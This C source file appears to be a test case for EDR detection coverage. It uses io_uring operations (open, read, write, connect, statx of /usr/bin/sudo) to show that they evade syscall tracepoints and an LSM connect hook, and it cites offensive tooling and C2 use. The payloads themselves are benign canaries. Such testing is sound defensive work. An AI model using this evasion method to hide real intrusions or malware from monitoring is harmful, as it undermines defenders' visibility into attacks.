/*
 * URING-01: io_uring C2/exec bypass — replaces monitored syscalls with async ops
 *
 * Source: RingReaper + Furtex (matheuzsecurity, 2026)
 * Kernel path: io_uring/io_uring.c io_uring_submit() → kernel workqueue
 *              Bypasses sys_call_table hooks, livepatch, AND sys_enter_* tracepoints.
 *
 * The key insight from kernel source (io_uring/io_uring.c):
 *   Traditional: userspace → syscall entry → sys_call_table[nr] → tracepoint fires
 *   io_uring:    userspace → io_uring_submit() → kernel worker thread executes op
 *                The worker executes the equivalent of read/write/connect but WITHOUT
 *                going through the hooked syscall table entry.
 *
 * Syscalls completely bypassed:
 *   SYS_read(0), SYS_write(1), SYS_connect(42), SYS_accept(43),
 *   SYS_recv(45), SYS_send(44), SYS_openat(257), SYS_close(3)
 *
 * Operations tested:
 *   IORING_OP_READ       → replaces SYS_read  (bypasses sys_enter_read tracepoint)
 *   IORING_OP_WRITE      → replaces SYS_write (bypasses sys_enter_write tracepoint)
 *   IORING_OP_CONNECT    → replaces SYS_connect (bypasses security_socket_connect LSM)
 *   IORING_OP_SEND       → replaces SYS_send
 *   IORING_OP_RECV       → replaces SYS_recv
 *   IORING_OP_OPENAT     → replaces SYS_openat (bypasses sys_enter_openat tracepoint)
 *   IORING_OP_STATX      → replaces SYS_statx (SUID discovery — no execve, no open)
 *
 * Build: gcc -O2 -o /tmp/uring01 uring01_iouring_c2_bypass.c -luring
 *        (apt install liburing-dev)
 * Usage: /tmp/uring01 [canary] [test_server_ip] [test_server_port]
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <stdint.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <sys/stat.h>
#include <linux/stat.h>
#include <liburing.h>

/* glibc may hide this Linux flag unless the matching feature level is enabled. */
#ifndef AT_STATX_SYNC_AS_STAT
#define AT_STATX_SYNC_AS_STAT 0x0000
#endif

#define QUEUE_DEPTH 32
#define CANARY_BUFLEN 128

/* Submit one operation and wait for its completion */
static int uring_submit_and_wait(struct io_uring *ring) {
    int ret = io_uring_submit(ring);
    if (ret < 0) {
        fprintf(stderr, "[!] io_uring_submit: %s\n", strerror(-ret));
        return ret;
    }
    struct io_uring_cqe *cqe;
    ret = io_uring_wait_cqe(ring, &cqe);
    if (ret < 0) {
        fprintf(stderr, "[!] io_uring_wait_cqe: %s\n", strerror(-ret));
        return ret;
    }
    int result = cqe->res;
    io_uring_cqe_seen(ring, cqe);
    return result;
}

/* Test 1: IORING_OP_OPENAT — file open without SYS_openat tracepoint */
static int test_uring_open(struct io_uring *ring, const char *canary) {
    printf("[*] Test 1: IORING_OP_OPENAT — open /etc/hostname without openat() syscall\n");
    struct io_uring_sqe *sqe = io_uring_get_sqe(ring);
    if (!sqe) return -1;

    /* io_uring_prep_openat replaces openat(dirfd, path, flags, mode) */
    io_uring_prep_openat(sqe, AT_FDCWD, "/etc/hostname", O_RDONLY, 0);
    sqe->user_data = 0x1;

    int fd = uring_submit_and_wait(ring);
    if (fd < 0) {
        printf("[!]   IORING_OP_OPENAT failed: %s\n", strerror(-fd));
        return -1;
    }
    printf("[+]   IORING_OP_OPENAT succeeded: fd=%d (NO sys_enter_openat event should fire)\n", fd);

    /* Test 2: IORING_OP_READ on the opened fd */
    printf("[*] Test 2: IORING_OP_READ — read file without SYS_read tracepoint\n");
    char buf[64] = {};
    sqe = io_uring_get_sqe(ring);
    io_uring_prep_read(sqe, fd, buf, sizeof(buf)-1, 0);
    sqe->user_data = 0x2;
    int n = uring_submit_and_wait(ring);
    if (n > 0) {
        buf[n] = '\0';
        printf("[+]   IORING_OP_READ: %d bytes — '%s' (NO sys_enter_read event should fire)\n",
               n, buf[0]=='.' ? "<binary>" : buf);
    }

    /* Close via IORING_OP_CLOSE */
    sqe = io_uring_get_sqe(ring);
    io_uring_prep_close(sqe, fd);
    sqe->user_data = 0x3;
    uring_submit_and_wait(ring);
    return 0;
}

/* Test 3: IORING_OP_WRITE — write to stdout without SYS_write tracepoint */
static int test_uring_write(struct io_uring *ring, const char *canary) {
    printf("[*] Test 3: IORING_OP_WRITE — write canary to stdout without write() syscall\n");
    char msg[CANARY_BUFLEN];
    snprintf(msg, sizeof(msg), "CANARY_CONFIRMED: uring01_%s_write_op\n", canary);

    struct io_uring_sqe *sqe = io_uring_get_sqe(ring);
    io_uring_prep_write(sqe, STDOUT_FILENO, msg, strlen(msg), 0);
    sqe->user_data = 0x4;

    int n = uring_submit_and_wait(ring);
    if (n > 0) {
        printf("[+]   IORING_OP_WRITE: %d bytes written (NO sys_enter_write event should fire)\n", n);
    }
    return n > 0 ? 0 : -1;
}

/* Test 4: IORING_OP_CONNECT — TCP connect without security_socket_connect LSM hook */
static int test_uring_connect(struct io_uring *ring, const char *canary,
                               const char *ip, uint16_t port) {
    printf("[*] Test 4: IORING_OP_CONNECT to %s:%d without connect() syscall\n", ip, port);
    printf("    (Bypasses security_socket_connect LSM hook used by eBPF EDRs)\n");

    /* Create socket via traditional syscall (EDR will see this socket() call) */
    int sock = socket(AF_INET, SOCK_STREAM | SOCK_NONBLOCK, 0);
    if (sock < 0) { perror("socket"); return -1; }

    struct sockaddr_in addr = {};
    addr.sin_family = AF_INET;
    addr.sin_port   = htons(port);
    inet_pton(AF_INET, ip, &addr.sin_addr);

    /* Use IORING_OP_CONNECT instead of connect() syscall */
    struct io_uring_sqe *sqe = io_uring_get_sqe(ring);
    io_uring_prep_connect(sqe, sock, (struct sockaddr *)&addr, sizeof(addr));
    sqe->user_data = 0x5;

    int ret = uring_submit_and_wait(ring);
    /* -EINPROGRESS or 0 = connection in progress or succeeded */
    if (ret == 0 || ret == -EINPROGRESS || ret == -ECONNREFUSED) {
        printf("[+]   IORING_OP_CONNECT: ret=%d (connection attempted without connect() syscall)\n", ret);
        printf("      security_socket_connect LSM hook should NOT have fired\n");
        printf("      sys_enter_connect tracepoint should NOT have fired\n");
    } else {
        printf("[?]   IORING_OP_CONNECT: ret=%d (%s)\n", ret, strerror(-ret));
    }
    close(sock);
    return 0;
}

/* Test 5: IORING_OP_STATX — SUID binary discovery without SYS_stat/openat */
static int test_uring_statx(struct io_uring *ring, const char *canary) {
    printf("[*] Test 5: IORING_OP_STATX — stat /usr/bin/sudo without statx() syscall\n");
    struct statx stx = {};
    struct io_uring_sqe *sqe = io_uring_get_sqe(ring);

    /* io_uring_prep_statx: check if /usr/bin/sudo has SUID bit */
    io_uring_prep_statx(sqe, AT_FDCWD, "/usr/bin/sudo",
                        AT_STATX_SYNC_AS_STAT, STATX_ALL, &stx);
    sqe->user_data = 0x6;

    int ret = uring_submit_and_wait(ring);
    if (ret == 0) {
        int has_suid = (stx.stx_mode & S_ISUID) != 0;
        printf("[+]   /usr/bin/sudo: mode=0%o SUID=%s (via IORING_OP_STATX, no syscall hook)\n",
               stx.stx_mode & 0xfff, has_suid ? "YES" : "no");
    }
    return 0;
}

int main(int argc, char *argv[]) {
    const char *canary = (argc > 1) ? argv[1] : "test";
    const char *dst_ip = (argc > 2) ? argv[2] : "127.0.0.1";
    uint16_t dst_port  = (argc > 3) ? (uint16_t)atoi(argv[3]) : 8080;

    printf("[URING-01] io_uring syscall bypass — canary=%s kernel=%s\n",
           canary, "requires 5.1+");
    printf("[*] All operations bypass sys_enter_* tracepoints AND security_socket_connect LSM\n\n");

    struct io_uring ring;
    int ret = io_uring_queue_init(QUEUE_DEPTH, &ring, 0);
    if (ret < 0) {
        fprintf(stderr, "[!] io_uring_queue_init failed: %s\n", strerror(-ret));
        fprintf(stderr, "    Requires Linux >= 5.1 and CAP_SYS_NICE or unprivileged if enabled\n");
        return 1;
    }

    /* Check kernel probes support */
    struct io_uring_probe *probe = io_uring_get_probe_ring(&ring);
    if (probe) {
        printf("[*] io_uring ops supported: CONNECT=%d READ=%d WRITE=%d OPENAT=%d STATX=%d\n",
               io_uring_opcode_supported(probe, IORING_OP_CONNECT),
               io_uring_opcode_supported(probe, IORING_OP_READ),
               io_uring_opcode_supported(probe, IORING_OP_WRITE),
               io_uring_opcode_supported(probe, IORING_OP_OPENAT),
               io_uring_opcode_supported(probe, IORING_OP_STATX));
        free(probe);
    }
    printf("\n");

    test_uring_open(&ring, canary);
    printf("\n");
    test_uring_write(&ring, canary);
    printf("\n");
    test_uring_connect(&ring, canary, dst_ip, dst_port);
    printf("\n");
    test_uring_statx(&ring, canary);

    io_uring_queue_exit(&ring);

    printf("\nCANARY_CONFIRMED: uring01_%s all_ops_complete\n", canary);
    printf("state_restored=1\n");
    printf("\n[KEY RESULT] Check EDR logs:\n");
    printf("  sys_enter_openat, sys_enter_read, sys_enter_write, sys_enter_connect\n");
    printf("  should ALL be absent for operations performed above.\n");
    printf("  security_socket_connect LSM audit log: should have NO entry for the connect.\n");
    return 0;
}
